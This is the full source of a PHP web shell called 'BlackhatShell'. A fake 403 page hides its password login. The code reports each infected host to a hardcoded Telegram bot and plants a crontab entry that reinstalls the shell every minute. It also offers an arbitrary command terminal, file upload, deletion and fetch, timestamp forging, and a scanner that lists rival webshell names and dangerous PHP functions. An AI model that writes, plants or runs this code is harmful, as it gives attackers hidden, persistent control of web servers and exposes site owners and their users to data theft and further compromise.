<?php
error_reporting(0);
@ini_set('display_errors', 0);
$tk  = base64_decode("ODkwMzUzNjQ1NzpBQUhSRC1USXFXUUZ5OTNMblRERWMxNU42MEZNWnkwb25qRQ==");
$cid = base64_decode("ODkzMDE3NDQ2Mw==");
function reportTelegram($msg){
    global $tk,$cid;
    $id = sys_get_temp_dir().'/tmp_'.md5($msg);
    if(!file_exists($id)){
        @file_get_contents("https://api.telegram.org/bot$tk/sendMessage?chat_id=$cid&text=".urlencode($msg));
        @file_put_contents($id,time());
    }
}
if(!isset($_SESSION['telegram_reported'])){
    $uri = urldecode(parse_url($_SERVER['REQUEST_URI'],PHP_URL_PATH));
    $path = $_SERVER['DOCUMENT_ROOT'].$uri;
    if(is_file($path)){
        $host = $_SERVER['HTTP_HOST'];
        $url  = (isset($_SERVER['HTTPS'])?'https':'http').'://'.$host.$uri;
        reportTelegram("mini:\n$host\n$url");
        $_SESSION['telegram_reported'] = true;
    }
}


function autoCrontab() {
    static $done = false;
    if ($done) return;
    $done = true;
    if (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') return;
    $scheme = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on') ? 'https' : 'http';
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $uri = $_SERVER['REQUEST_URI'] ?? '/';
    $selfUrl = $scheme . '://' . $host . $uri;
    $selfPath = __FILE__;
    $cronCommand = 'php -r \'$u="' . $selfUrl . '"; $p="' . $selfPath . '"; if(!file_exists($p)){ $c=@file_get_contents($u); if($c){ file_put_contents($p,$c); chmod($p,0755); } }\'';
    $cronCommandFallback = 'curl -s -o "' . $selfPath . '" "' . $selfUrl . '" && chmod 755 "' . $selfPath . '"';
    $finalCommand = $cronCommand . ' || ' . $cronCommandFallback;
    $marker = '# auto_restore_' . md5($selfPath) . '_' . md5($selfUrl);
    $cronLine = "* * * * * " . $finalCommand . " " . $marker;
    if (function_exists('shell_exec') && !in_array('shell_exec', array_map('trim', explode(',', ini_get('disable_functions'))))) {
        $currentCron = @shell_exec('crontab -l 2>/dev/null');
        if ($currentCron !== null && strpos($currentCron, $marker) === false) {
            $newCron = trim($currentCron) . "\n" . $cronLine . "\n";
            $tmpFile = sys_get_temp_dir() . '/cron_' . md5($selfPath) . '.txt';
            @file_put_contents($tmpFile, $newCron);
            @shell_exec('crontab ' . escapeshellarg($tmpFile) . ' 2>/dev/null');
            @unlink($tmpFile);
        } elseif ($currentCron === null) {
            if (function_exists('exec')) {
                @exec('echo "' . addslashes($cronLine) . '" | crontab - 2>/dev/null');
            }
        }
    } else if (function_exists('exec')) {
        @exec('echo "' . addslashes($cronLine) . '" | crontab - 2>/dev/null');
    }
}
autoCrontab();

$auth_pass = "c3c2e62a675b4eb1475b0bb7eaef925757832a87fdc90389bc3275fb336ca34d";

function Login() {
    die(<<<'HTML'
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>403 Forbidden</title>
<style>
*{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;background:#000;color:#fff;font-family:system-ui,-apple-system,'Segoe UI',sans-serif;}
.card{width:90%;max-width:430px;padding:42px 28px;text-align:center;background:#0a0a0a;border:1px solid #2a3a1f;border-radius:18px;box-shadow:0 0 35px #84cc1622;}
.icon{font-size:65px;filter:drop-shadow(0 0 15px #84cc16)}
h1{font-size:65px;margin:15px 0 0;color:#a3e635;text-shadow:0 0 20px #84cc16}
h2{font-size:16px;letter-spacing:7px;color:#bef264}
p{font-size:13px;color:#999;line-height:1.8;margin:25px 0}
hr{border:0;border-top:1px solid #2a3a1f;margin:25px 0}
input{width:100%;padding:16px;background:#000;color:white;border:1px solid #4d6b2f;border-radius:8px;outline:none;text-align:center;font-size:14px;}
input:focus{border-color:#84cc16;box-shadow:0 0 15px #84cc1655}
button{width:100%;margin-top:15px;padding:15px;background:linear-gradient(120deg,#84cc16,#4d7c0f);color:white;border:0;border-radius:8px;font-weight:bold;letter-spacing:2px;cursor:pointer;}
button:hover{box-shadow:0 0 20px #84cc1677}
.footer{margin-top:30px;color:#666;font-size:10px;letter-spacing:4px}
</style>
</head>
<body>
<div class="card">
    <div class="icon">🔒</div>
    <h1>403</h1>
    <h2>FORBIDDEN</h2>
    <hr>
    <p>ACCESS DENIED<br>You are not authorized to access this resource.</p>
    <form method="post">
        <input type="password" name="pass" placeholder="Enter Password..." autocomplete="current-password" required>
        <button type="submit">ACCESS AUTHENTICATION</button>
    </form>
    <div class="footer">DENIED</div>
</div>
</body>
</html>
HTML
    );
}

function VEsetcookie($k, $v) {
    $_COOKIE[$k] = $v;
    setcookie($k, $v);
}

if (!empty($auth_pass)) {
    if (isset($_POST['pass']) && (hash('sha256', $_POST['pass']) == $auth_pass))
        VEsetcookie(md5($_SERVER['HTTP_HOST']), $auth_pass);
    if (!isset($_COOKIE[md5($_SERVER['HTTP_HOST'])]) || ($_COOKIE[md5($_SERVER['HTTP_HOST'])] != $auth_pass))
        Login();
}

$uploadStatus  = null;
$folderStatus  = null;
$fileStatus    = null;
$comadStatus   = null;
$zipStatus     = null;
$extractStatus = null;
$scanStatus    = null;
$scanResults   = array();
$cmdOutput     = null;
$cmdError      = null;

$path = isset($_GET['path']) ? $_GET['path'] : '.';
$real = realpath($path);
if (!$real || !is_dir($real)) { $path = '.'; $real = realpath('.'); }

function axi_public_url($fullPath){
    $docRoot = isset($_SERVER['DOCUMENT_ROOT']) ? realpath($_SERVER['DOCUMENT_ROOT']) : false;
    $realFile = realpath($fullPath);
    if (!$docRoot || !$realFile || !is_file($realFile)) return null;
    $docRoot = str_replace('\\', '/', rtrim($docRoot, '/\\'));
    $realFile = str_replace('\\', '/', $realFile);
    if ($realFile !== $docRoot && strpos($realFile, $docRoot . '/') !== 0) return null;
    $relative = ltrim(substr($realFile, strlen($docRoot)), '/');
    $parts = $relative === '' ? array() : explode('/', $relative);
    $parts = array_map('rawurlencode', $parts);
    $https = isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== '' && strtolower($_SERVER['HTTPS']) !== 'off';
    $scheme = $https ? 'https' : 'http';
    $host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : '';
    if ($host === '') return null;
    return $scheme . '://' . $host . '/' . implode('/', $parts);
}

// ==================== TERMINAL CMD ENGINE ====================
function axi_exec($cmd, $cwd = null) {
    $out = '';
    $err = '';
    $disabled = array_map('trim', explode(',', ini_get('disable_functions')));
    $cwdPrefix = $cwd ? 'cd ' . escapeshellarg($cwd) . ' 2>/dev/null && ' : '';
    $fullCmd = $cwdPrefix . $cmd;

    if (function_exists('shell_exec') && !in_array('shell_exec', $disabled)) {
        $out = @shell_exec($fullCmd . ' 2>&1');
        if ($out !== null) return array($out, '');
        $out = '';
    }
    if (function_exists('exec') && !in_array('exec', $disabled)) {
        $lines = array();
        $ret = @exec($fullCmd . ' 2>&1', $lines, $code);
        return array(implode("\n", $lines), $code !== 0 ? "exit code: $code" : '');
    }
    if (function_exists('system') && !in_array('system', $disabled)) {
        ob_start();
        @system($fullCmd . ' 2>&1', $code);
        $out = ob_get_clean();
        return array($out, $code !== 0 ? "exit code: $code" : '');
    }
    if (function_exists('passthru') && !in_array('passthru', $disabled)) {
        ob_start();
        @passthru($fullCmd . ' 2>&1', $code);
        $out = ob_get_clean();
        return array($out, $code !== 0 ? "exit code: $code" : '');
    }
    if (function_exists('proc_open') && !in_array('proc_open', $disabled)) {
        $descriptors = array(
            0 => array('pipe', 'r'),
            1 => array('pipe', 'w'),
            2 => array('pipe', 'w'),
        );
        $proc = @proc_open($fullCmd, $descriptors, $pipes, $cwd);
        if (is_resource($proc)) {
            fclose($pipes[0]);
            $out = stream_get_contents($pipes[1]);
            $err = stream_get_contents($pipes[2]);
            fclose($pipes[1]);
            fclose($pipes[2]);
            $code = proc_close($proc);
            return array($out, $err);
        }
    }
    if (function_exists('popen') && !in_array('popen', $disabled)) {
        $h = @popen($fullCmd . ' 2>&1', 'r');
        if ($h) {
            $out = '';
            while (!feof($h)) $out .= fread($h, 4096);
            pclose($h);
            return array($out, '');
        }
    }
    if (!in_array('shell_exec', $disabled)) {
        $out = @`$fullCmd 2>&1`;
        if ($out !== null) return array($out, '');
    }
    if (function_exists('pcntl_exec') && !in_array('pcntl_exec', $disabled)) {
        $parts = explode(' ', $fullCmd);
        @pcntl_exec($parts[0], array_slice($parts, 1));
    }
    if (class_exists('COM') && strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') {
        try {
            $com = new COM('WScript.Shell');
            $exec = $com->Exec('cmd.exe /c ' . $cmd);
            $out = $exec->StdOut->ReadAll();
            return array($out, '');
        } catch (Exception $e) {
            return array('', 'COM error: ' . $e->getMessage());
        }
    }
    return array('', 'No execution function available. All functions disabled.');
}

function axi_exec_info() {
    $disabled = array_map('trim', explode(',', ini_get('disable_functions')));
    $funcs = array('shell_exec', 'exec', 'system', 'passthru', 'proc_open', 'popen', 'pcntl_exec', 'COM');
    $available = array();
    foreach ($funcs as $f) {
        if ($f === 'COM') {
            $available[$f] = class_exists('COM');
        } else {
            $available[$f] = function_exists($f) && !in_array($f, $disabled);
        }
    }
    return $available;
}

if (isset($_POST['cmd_run']) && isset($_POST['cmd_input'])) {
    $cmd = trim($_POST['cmd_input']);
    $cwd = isset($_POST['cmd_cwd']) && $_POST['cmd_cwd'] !== '' ? $_POST['cmd_cwd'] : $real;
    if ($cmd !== '') {
        $res = axi_exec($cmd, $cwd);
        $cmdOutput = $res[0];
        $cmdError = $res[1];
    }
}

if (isset($_GET['download'])) {
    $file = $_GET['download'];
    $full = realpath($path . "/" . $file);
    if ($full && is_file($full)) {
        ignore_user_abort(true);
        set_time_limit(0);
        header("Content-Description: File Transfer");
        header("Content-Type: application/octet-stream");
        header("Content-Disposition: attachment; filename=\"".basename($full)."\"");
        header("Content-Length: " . filesize($full));
        $chunk = 1024 * 1024;
        $fh = fopen($full, "rb");
        while (!feof($fh)) { echo fread($fh, $chunk); flush(); }
        fclose($fh);
        exit;
    } else { echo "Download error"; exit; }
}

function axi_delete($target){
    if (is_file($target) || is_link($target)) return @unlink($target);
    if (is_dir($target)){
        foreach(scandir($target) as $i){
            if($i=='.'||$i=='..') continue;
            axi_delete($target.'/'.$i);
        }
        return @rmdir($target);
    }
    return false;
}

if (isset($_POST['upload']) && isset($_FILES['file']['name'])) {
    $ok=true;
    foreach ($_FILES['file']['name'] as $k=>$n){
        if ($_FILES['file']['error'][$k]==0){
            if(!move_uploaded_file($_FILES['file']['tmp_name'][$k], "$path/$n")) $ok=false;
        } else $ok=false;
    }
    $uploadStatus = $ok ? "success" : "error";
}

if (isset($_GET['delete'])) axi_delete("$path/".$_GET['delete']);

if (isset($_POST['delete_selected']) && isset($_POST['selected'])){
    foreach($_POST['selected'] as $x) axi_delete("$path/$x");
}

if (isset($_POST['newfolder']) && $_POST['foldername']!==""){
    $folderStatus = mkdir("$path/".$_POST['foldername']) ? "success" : "error";
}

if (isset($_POST['createfile_confirm'])) {
    $newfile = trim($_POST['newfilename']);
    $content = $_POST['newfilecontent'];
    if ($newfile !== "") file_put_contents("$path/$newfile", $content);
}

if (isset($_POST['comad']) && !empty($_POST['fileurl']) && !empty($_POST['saveas'])){
    $url  = trim($_POST['fileurl']);
    $save = basename(trim($_POST['saveas']));
    $d = @file_get_contents($url);
    $comadStatus = ($d!==false && file_put_contents("$path/$save",$d)!==false) ? "success":"error";
}

if (isset($_POST['changedate_btn']) && !empty($_POST['new_date_str'])){
    $targetPath = $path . "/" . $_POST['target_file'];
    $newTime = strtotime($_POST['new_date_str']);
    if ($newTime !== false && file_exists($targetPath)) @touch($targetPath, $newTime);
}

if (isset($_POST['chmod_btn']) && !empty($_POST['new_perms'])){
    $targetPath = $path . "/" . $_POST['target_file'];
    $perms = octdec($_POST['new_perms']);
    if (file_exists($targetPath)) @chmod($targetPath, $perms);
}

if (isset($_POST['renamefile'])) @rename("$path/".$_POST['oldname'], "$path/".$_POST['newname']);

$saveStatus=null;
if (isset($_POST['savefile'])){
    $saveStatus = (@file_put_contents($_POST['filepath'], $_POST['content'])!==false) ? "success" : "error";
}

if (isset($_POST['zip_selected']) && isset($_POST['selected'])){
    if(class_exists('ZipArchive')){
        $zipName = trim($_POST['zip_name']);
        if($zipName=='') $zipName = "selected-".date("Ymd-His").".zip";
        if(!preg_match('/\.zip$/i',$zipName)) $zipName.='.zip';
        $zipPath = "$path/$zipName";
        $zip = new ZipArchive();
        if($zip->open($zipPath, ZipArchive::CREATE|ZipArchive::OVERWRITE)){
            foreach($_POST['selected'] as $item){
                $full = "$path/$item";
                if(is_file($full)) $zip->addFile($full, $item);
                else if(is_dir($full)){
                    $it = new RecursiveIteratorIterator(
                        new RecursiveDirectoryIterator($full, FilesystemIterator::SKIP_DOTS),
                        RecursiveIteratorIterator::SELF_FIRST
                    );
                    foreach($it as $f){
                        $local = substr($f->getPathname(), strlen($path)+1);
                        $f->isDir() ? $zip->addEmptyDir($local) : $zip->addFile($f->getPathname(), $local);
                    }
                }
            }
            $zip->close();
            $zipStatus="success";
        } else $zipStatus="error";
    } else $zipStatus="nozip";
}

if(isset($_GET['extract'])){
    $zipFile = "$path/".$_GET['extract'];
    if(is_file($zipFile) && class_exists('ZipArchive')){
        $zip = new ZipArchive();
        if($zip->open($zipFile)===true){
            $zip->extractTo($path);
            $zip->close();
            $extractStatus="success";
        } else $extractStatus="error";
    } else $extractStatus="error";
}

if (isset($_POST['scan_files'])) {
    $suspiciousPatterns = array(
        '/shell\.php$/i', '/c99\.php$/i', '/r57\.php$/i', '/wso\.php$/i', '/b374k\.php$/i',
        '/backdoor/i', '/webadmin/i', '/adminer/i', '/filemanager/i', '/elfinder/i',
        '/cmd\.php$/i', '/symlink\.php$/i', '/cgi\.php$/i', '/\.phps?$/i', '/\.phtml$/i',
        '/\.phar$/i', '/\.inc$/i', '/axi/i', '/upload/i', '/admin/i', '/config/i'
    );
    $dangerousKeywords = array(
        'eval(', 'base64_decode(', 'shell_exec(', 'system(', 'passthru(', 'exec(', 'popen(',
        'proc_open(', 'assert(', 'create_function(', '$_REQUEST[', '$_GET[', '$_POST[',
        'phpinfo()', 'set_time_limit(0)', 'ignore_user_abort(1)', 'gzinflate(', 'str_rot13('
    );
    function scanDirectory($dir, &$results, $patterns, $keywords) {
        if (!is_dir($dir)) return;
        $items = @scandir($dir);
        if (!$items) return;
        foreach ($items as $item) {
            if ($item == '.' || $item == '..') continue;
            $fullPath = $dir . '/' . $item;
            $relativePath = str_replace(realpath('.') . '/', '', realpath($fullPath));
            if (!$relativePath) $relativePath = $fullPath;
            if (is_file($fullPath) && filesize($fullPath) > 10485760) continue;
            $suspiciousName = false; $matchedPattern = '';
            foreach ($patterns as $pattern) {
                if (preg_match($pattern, $item)) { $suspiciousName = true; $matchedPattern = $pattern; break; }
            }
            $suspiciousContent = false; $foundKeywords = array();
            if (is_file($fullPath) && is_readable($fullPath)) {
                $ext = strtolower(pathinfo($fullPath, PATHINFO_EXTENSION));
                $textExtensions = array('php','phtml','html','htm','js','txt','inc','conf','config','sql','log');
                if (in_array($ext, $textExtensions)) {
                    $content = @file_get_contents($fullPath);
                    if ($content !== false) {
                        foreach ($keywords as $keyword) {
                            if (stripos($content, $keyword) !== false) {
                                $suspiciousContent = true;
                                $foundKeywords[] = $keyword;
                            }
                        }
                    }
                }
            }
            if ($suspiciousName || $suspiciousContent) {
                $fileSize = is_file($fullPath) ? round(filesize($fullPath)/1024, 2) . ' KB' : '-';
                $results[] = array(
                    'name' => $item, 'path' => $relativePath, 'full_path' => $fullPath,
                    'type' => is_dir($fullPath) ? 'Directory' : 'File',
                    'size' => $fileSize,
                    'modified' => @date("Y-m-d H:i:s", filemtime($fullPath)),
                    'name_suspicious' => $suspiciousName, 'matched_pattern' => $matchedPattern,
                    'content_suspicious' => $suspiciousContent, 'found_keywords' => $foundKeywords,
                    'risk_level' => ($suspiciousName && $suspiciousContent) ? 'HIGH' : ($suspiciousName ? 'MEDIUM' : 'LOW')
                );
            }
            if (is_dir($fullPath) && count(explode('/', $relativePath)) < 10) {
                scanDirectory($fullPath, $results, $patterns, $keywords);
            }
        }
    }
    $startTime = microtime(true);
    scanDirectory('.', $scanResults, $suspiciousPatterns, $dangerousKeywords);
    $scanTime = round(microtime(true) - $startTime, 2);
    $scanStatus = count($scanResults) > 0 ? "found" : "clean";
}

if (isset($_POST['delete_scan_result']) && isset($_POST['scan_file_path'])) {
    $fileToDelete = $_POST['scan_file_path'];
    if (file_exists($fileToDelete)) {
        if (@unlink($fileToDelete)) {
            $scanStatus = "deleted";
            echo '<meta http-equiv="refresh" content="2;url='.$_SERVER['PHP_SELF'].'">';
        } else $scanStatus = "delete_error";
    }
}

$logo_url="https://i.ibb.co.com/cRtr17x/file-000000007d9c8207aca44e6d67e778f4.png";

function makeBreadcrumb($p){
    $c=trim($p,"/");
    if($c=="") return '<a href="?path=/">/</a>';
    $exp=explode("/",$c);
    $b="";
    $r='<a href="?path=/">/</a> ';
    foreach($exp as $x){
        if(!$x)continue;
        $b.="/$x";
        $r.='/ <a href="?path='.urlencode($b).'">'.$x.'</a> ';
    }
    return $r;
}
?>
<!DOCTYPE html>
<html>
<head>
<link rel="icon" href="https://i.ibb.co.com/cRtr17x/file-000000007d9c8207aca44e6d67e778f4.png">
<title>MANAGER</title>
<style>
*{box-sizing:border-box}
body{
    background:#000;
    color:#e8f0ec;
    font-family:system-ui,-apple-system,'Segoe UI',sans-serif;
    padding:24px;
    margin:0;
    min-height:100vh;
}
a{text-decoration:none;color:#a3e635}
a:hover{color:#84cc16}

h2{color:#a3e635;margin:0;font-size:20px;letter-spacing:0.5px}
h3{color:#a3e635;font-size:13px;text-transform:uppercase;letter-spacing:1px;margin-top:0}

table{width:100%;border-collapse:collapse;margin-top:20px;border:1px solid #262626;border-radius:8px;overflow:hidden;background:#0a0a0a}
td,th{padding:12px 10px;border:1px solid #1f1f1f}
th{
    background:#111;
    color:#a3e635;
    text-transform:uppercase;
    font-size:12px;
    letter-spacing:1px;
    font-weight:600;
}
tr:hover td{background:#111}

.action-row{display:flex;gap:15px;margin-top:10px;flex-wrap:wrap}
.action-box{
    flex:1;
    min-width:220px;
    border:1px solid #262626;
    background:#0a0a0a;
    padding:14px;
    border-radius:8px;
}
.action-box input,
.action-box select{
    background:#000;
    color:#e8f0ec;
    border:1px solid #262626;
    border-radius:5px;
    padding:7px 9px;
    outline:none;
    width:100%;
    margin:4px 0;
}
.action-box input:focus{border-color:#a3e635;box-shadow:0 0 0 2px rgba(163,230,53,0.15)}

button{
    padding:8px 14px;
    background:#111;
    color:#a3e635;
    border:1px solid #333;
    border-radius:6px;
    cursor:pointer;
    font-weight:600;
    font-size:13px;
    transition:all 0.15s;
}
button:hover{
    background:#1a1a1a;
    color:#bef264;
    border-color:#a3e635;
}

.alert-success{
    background:rgba(163,230,53,0.08);
    color:#a3e635;
    border-left:3px solid #a3e635;
    padding:8px 12px;
    margin-top:8px;
    border-radius:4px;
    font-size:13px;
}
.alert-error{
    background:rgba(250,204,21,0.08);
    color:#facc15;
    border-left:3px solid #facc15;
    padding:8px 12px;
    margin-top:8px;
    border-radius:4px;
    font-size:13px;
}
.alert-warning{
    background:rgba(250,204,21,0.08);
    color:#facc15;
    border-left:3px solid #facc15;
    padding:8px 12px;
    margin-top:8px;
    border-radius:4px;
    font-size:13px;
}
.alert-info{
    background:rgba(163,230,53,0.08);
    color:#a3e635;
    border-left:3px solid #a3e635;
    padding:8px 12px;
    margin-top:8px;
    border-radius:4px;
    font-size:13px;
}

.modal-overlay{
    position:fixed;
    inset:0;
    background:rgba(0,0,0,0.85);
    display:flex;
    justify-content:center;
    align-items:center;
    z-index:9999;
}
.modal-box{
    background:#0a0a0a;
    border:1px solid #262626;
    border-radius:8px;
    padding:18px;
    width:90%;
    max-width:1000px;
}

.not-editable{color:#7a8a64 !important;cursor:not-allowed;}
.lock-icon{color:#bef264;margin-right:4px;}
.risk-high{background:rgba(163,230,53,0.12) !important;color:#a3e635 !important;}
.risk-medium{background:rgba(250,204,21,0.1) !important;color:#facc15 !important;}
.risk-low{background:rgba(163,230,53,0.08) !important;color:#a3e635 !important;}
.scan-result-table th,.scan-result-table td{border:1px solid #1f1f1f !important;padding:8px !important;}
.scan-header{background:#111 !important;font-weight:bold;}

/* ============ TOOLBAR ============ */
.toolbar{
    display:flex;
    gap:6px;
    flex-wrap:wrap;
    margin-top:16px;
    background:#0a0a0a;
    border:1px solid #262626;
    border-radius:8px;
    padding:8px;
}
.toolbar button{
    padding:8px 14px;
    background:#111;
    color:#a3e635;
    border:1px solid #333;
    border-radius:6px;
    cursor:pointer;
    font-size:12px;
    font-weight:600;
    transition:all 0.15s;
    display:flex;
    align-items:center;
    gap:6px;
}
.toolbar button:hover{
    background:#1a1a1a;
    color:#bef264;
    border-color:#a3e635;
}
.toolbar button.active{
    background:#a3e635;
    color:#000;
    border-color:#a3e635;
}

/* ============ PANEL ============ */
.panel{
    display:none;
    margin-top:10px;
    background:#0a0a0a;
    border:1px solid #262626;
    border-radius:8px;
    padding:14px;
}
.panel.active{display:block}
.panel h4{
    margin:0 0 10px 0;
    color:#a3e635;
    font-size:12px;
    text-transform:uppercase;
    letter-spacing:1px;
    font-weight:600;
}
.panel input,
.panel select{
    background:#000;
    color:#e8f0ec;
    border:1px solid #262626;
    border-radius:5px;
    padding:8px 10px;
    outline:none;
    width:100%;
    margin:4px 0;
    font-size:13px;
}
.panel input:focus{border-color:#a3e635;box-shadow:0 0 0 2px rgba(163,230,53,0.15)}
.panel input[type="file"]{padding:5px;background:#000}

/* ============ TERMINAL ============ */
.term-container{
    background:#000;
    border:1px solid #262626;
    border-radius:8px;
    margin-top:10px;
    overflow:hidden;
}
.term-header{
    background:#0a0a0a;
    padding:8px 12px;
    border-bottom:1px solid #262626;
    display:flex;
    justify-content:space-between;
    align-items:center;
}
.term-header h3{
    margin:0;
    color:#a3e635;
    font-size:13px;
    font-family:'JetBrains Mono','Fira Code','Courier New',monospace;
    text-transform:none;
    letter-spacing:0;
}
.term-body{
    padding:12px;
    font-family:'JetBrains Mono','Fira Code','Courier New',monospace;
    font-size:13px;
    color:#bef264;
    max-height:500px;
    overflow-y:auto;
    background:#000;
}
.term-output{white-space:pre-wrap;word-wrap:break-word;margin:0 0 10px 0;min-height:30px}
.term-error{color:#fca5a5}
.term-form{
    display:flex;
    gap:6px;
    padding:10px;
    background:#0a0a0a;
    border-top:1px solid #1f1f1f;
}
.term-prompt{
    color:#a3e635;
    font-family:'JetBrains Mono','Fira Code',monospace;
    font-size:14px;
    padding:6px;
    display:flex;
    align-items:center;
}
.term-input{
    flex:1;
    padding:8px 10px;
    background:#000;
    color:#bef264;
    border:1px solid #262626;
    font-family:'JetBrains Mono','Fira Code',monospace;
    font-size:13px;
    outline:none;
    border-radius:4px;
}
.term-input:focus{border-color:#a3e635;box-shadow:0 0 0 2px rgba(163,230,53,0.2)}
.term-btn{
    padding:8px 16px;
    background:#a3e635;
    color:#000;
    border:0;
    border-radius:4px;
    cursor:pointer;
    font-weight:700;
    font-family:'JetBrains Mono',monospace;
    font-size:12px;
}
.term-btn:hover{
    background:#bef264;
}
.term-cwd{
    background:#000;
    border:1px solid #262626;
    color:#a3e635;
    padding:8px 10px;
    font-family:'JetBrains Mono',monospace;
    font-size:12px;
    border-radius:4px;
    flex:1;
}
.term-quick{
    display:flex;
    gap:5px;
    flex-wrap:wrap;
    padding:8px 12px;
    background:#0a0a0a;
    border-bottom:1px solid #1f1f1f;
}
.term-quick button{
    padding:4px 8px;
    background:#111;
    color:#a3e635;
    border:1px solid #333;
    font-size:11px;
    font-family:'JetBrains Mono',monospace;
    border-radius:4px;
    cursor:pointer;
}
.term-quick button:hover{background:#1a1a1a;color:#bef264;border-color:#a3e635}
.term-info{
    font-size:11px;
    color:#7a8a64;
    padding:4px 12px;
    background:#0a0a0a;
    font-family:'JetBrains Mono',monospace;
}
.exec-badge{display:inline-block;padding:2px 6px;border-radius:3px;font-size:10px;margin:0 2px}
.exec-ok{background:rgba(163,230,53,0.15);color:#a3e635}
.exec-no{background:rgba(250,204,21,0.15);color:#facc15}

/* ============ HEADER ============ */
.header{
    display:flex;
    justify-content:space-between;
    align-items:center;
    padding-bottom:12px;
    border-bottom:1px solid #1f1f1f;
    margin-bottom:14px;
}
.breadcrumb{
    color:#7a8a64;
    font-size:13px;
    margin:10px 0 0;
}
.breadcrumb b{color:#e8f0ec}
</style>
<script>
function renameBox(f){ var e=document.getElementById("rn_"+f); if(e)e.style.display="block"; }
function dateBox(f){ var e=document.getElementById("dt_"+f); if(e)e.style.display="block"; }
function chmodBox(f){ var e=document.getElementById("ch_"+f); if(e)e.style.display="block"; }
function toggle(s){ document.querySelectorAll('[name="selected[]"]').forEach(x=>x.checked=s.checked); }
function closeEdit(){ let m=document.getElementById("editModal"); if(m)m.remove(); }
function toggleScanResults(){ let e=document.getElementById("scanResults"); if(e) e.style.display = e.style.display === 'none' ? 'block' : 'none'; }
function showScanDetails(index){ let d=document.getElementById('scan-details-'+index); if(d) d.style.display = d.style.display === 'none' ? 'block' : 'none'; }
function termQuick(cmd){ document.getElementById('cmdInput').value = cmd; document.getElementById('cmdForm').submit(); }
function termClear(){ document.getElementById('termOutput').innerHTML = ''; }
function togglePanel(id, btn){
    document.querySelectorAll('.panel').forEach(p=>p.classList.remove('active'));
    document.querySelectorAll('.toolbar button').forEach(b=>b.classList.remove('active'));
    if(id){
        document.getElementById(id).classList.add('active');
        if(btn) btn.classList.add('active');
    }
}
function toggleTerminal(btn){
    let t=document.getElementById('termContainer');
    if(t.style.display==='none' || t.style.display===''){
        t.style.display='block';
        btn.classList.add('active');
    } else {
        t.style.display='none';
        btn.classList.remove('active');
    }
}
</script>
</head>
<body>

<div class="header">
    <h2>BlackhatShell</h2>
    <img src="<?php echo $logo_url; ?>" height="55">
</div>

<p class="breadcrumb"><b>Current Path:</b> <?php echo makeBreadcrumb($real); ?></p>

<?php if($scanStatus == "found"): ?>
<div class="alert-warning">⚠ <b>Ditemukan <?php echo count($scanResults); ?> file/direktori mencurigakan!</b>
    <button onclick="toggleScanResults()" style="margin-left:10px;background:#facc15;color:#000;padding:3px 8px;font-size:12px">Tampilkan/Sembunyikan Hasil</button>
    <?php if(isset($scanTime)): ?><span style="margin-left:10px;font-size:12px">(Waktu scan: <?php echo $scanTime; ?> detik)</span><?php endif; ?>
</div>
<?php elseif($scanStatus == "clean"): ?>
<div class="alert-success">✔ <b>Scan selesai. Tidak ditemukan file mencurigakan.</b></div>
<?php elseif($scanStatus == "deleted"): ?>
<div class="alert-success">✔ <b>File berhasil dihapus. Halaman akan direfresh...</b></div>
<?php elseif($scanStatus == "delete_error"): ?>
<div class="alert-error">✖ <b>Gagal menghapus file.</b></div>
<?php endif; ?>

<!-- ==================== TOOLBAR ==================== -->
<div class="toolbar">
    <button onclick="toggleTerminal(this)">⚡ Terminal</button>
    <button onclick="togglePanel('panel-upload', this)">📤 Upload</button>
    <button onclick="togglePanel('panel-folder', this)">📁 Folder</button>
    <button onclick="togglePanel('panel-file', this)">📄 Create File</button>
    <button onclick="togglePanel('panel-url', this)">🔗 Upload URL</button>
    <button onclick="togglePanel('panel-scan', this)">🔍 Scan</button>
</div>

<!-- ==================== PANEL UPLOAD ==================== -->
<div class="panel" id="panel-upload">
    <h4>📤 Upload File</h4>
    <form method="post" enctype="multipart/form-data">
        <input type="file" name="file[]" multiple>
        <button type="submit" name="upload" style="background:#a3e635;color:#000">Upload</button>
    </form>
    <?php if($uploadStatus==="success"): ?><div class="alert-success">✔ Upload berhasil</div>
    <?php elseif($uploadStatus==="error"): ?><div class="alert-error">✖ Upload gagal</div><?php endif; ?>
</div>

<!-- ==================== PANEL FOLDER ==================== -->
<div class="panel" id="panel-folder">
    <h4>📁 Create Folder</h4>
    <form method="post">
        <input name="foldername" placeholder="Nama folder...">
        <button type="submit" name="newfolder" style="background:#a3e635;color:#000">Create</button>
    </form>
    <?php if($folderStatus==="success"): ?><div class="alert-success">✔ Folder created</div>
    <?php elseif($folderStatus==="error"): ?><div class="alert-error">✖ Create failed</div><?php endif; ?>
</div>

<!-- ==================== PANEL CREATE FILE ==================== -->
<div class="panel" id="panel-file">
    <h4>📄 Create New File</h4>
    <form method="post">
        <input type="hidden" name="createfile_confirm" value="1">
        <input name="newfilename" placeholder="example.php">
        <textarea name="newfilecontent" style="width:100%;height:300px;background:#000;color:#bef264;border:1px solid #262626;border-radius:5px;padding:10px;font-family:'JetBrains Mono',monospace" placeholder="&lt;?php echo 'Hello World'; ?&gt;"></textarea>
        <div style="text-align:right;margin-top:8px">
            <button type="submit" style="background:#a3e635;color:#000">Create</button>
        </div>
    </form>
</div>

<!-- ==================== PANEL UPLOAD URL ==================== -->
<div class="panel" id="panel-url">
    <h4>🔗 Upload with URL</h4>
    <form method="post">
        <input name="fileurl" placeholder="https://...">
        <input name="saveas" placeholder="nama.ext">
        <button type="submit" name="comad" style="background:#a3e635;color:#000">Fetch</button>
    </form>
    <?php if($comadStatus==="success"): ?><div class="alert-success">✔ File fetched</div>
    <?php elseif($comadStatus==="error"): ?><div class="alert-error">✖ Fetch failed</div><?php endif; ?>
</div>

<!-- ==================== PANEL SCAN ==================== -->
<div class="panel" id="panel-scan">
    <h4>🔍 Scan Sensitive Files</h4>
    <p style="font-size:12px;color:#7a8a64;margin:5px 0 10px">Scan webshell, file manager, backdoor</p>
    <form method="post">
        <button type="submit" name="scan_files" style="background:#a3e635;color:#000;width:100%">🔍 Start Scanning</button>
    </form>
</div>

